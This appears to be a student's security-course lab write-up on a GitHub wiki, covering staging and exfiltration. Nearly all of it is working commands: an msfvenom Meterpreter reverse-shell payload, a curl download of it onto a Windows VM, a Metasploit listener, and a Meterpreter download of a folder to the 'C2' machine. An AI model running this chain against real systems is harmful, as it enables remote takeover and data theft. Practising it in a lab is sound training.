## [Main Doc😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-4-%E2%80%90-Staging-and-Exfiltration)

<img width="630" height="142" alt="image" src="https://github.com/user-attachments/assets/96ea3b71-c854-4f5b-8faa-13425decb306" />

***

# 🌲Part A: Reverse Shell Setup🌲 

### ⚡1. Generate a Meterpreter payload for your Windows VM and don’t use port 4444⚡
* On your _Kali machine_ run this command: 
   * `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=5555 -f exe > exfil.exe`
   * `python3 -m http.server 8000`

* Curl the command on your _Windows machine_: 
   * c`url.exe http://10.0.17.49:8000/exfil.exe -o exfil.exe`

### ⚡2. Start a listener on your _Kali_/C2 server⚡
* Open msf console with the following command: 
   * `msfconsole -q`
   * `use exploit/multi/handler`
   * `set payload windows/x64/meterpreter/reverse_tcp`
   * `set LHOST 10.0.17.39`
   * `set LPORT 5555`
   * `set ExitOnSession false`
   * `exploit -j`

### ⚡3. Run the payload on your _Windows VM_ and verify you get a Meterpreter session⚡
   * `.\exfil.exe`

### ⚡4. Start your new session on _Kali_⚡
   * `sessions -l`
   * `sessions -i 1`

# 🌲Part B: File Exfiltration🌲
**Read the Meterpreter documentation on exfiltration commands**
### ⚡1. Use the download command to transfer each archive from C:\temp\ to your c2 server⚡
   * `download -r C:\\temp\\archives /home/kali/Desktop/`

### ⚡2. Verify each file transferred completely to your c2⚡
   * `ls -la ~/Desktop/`









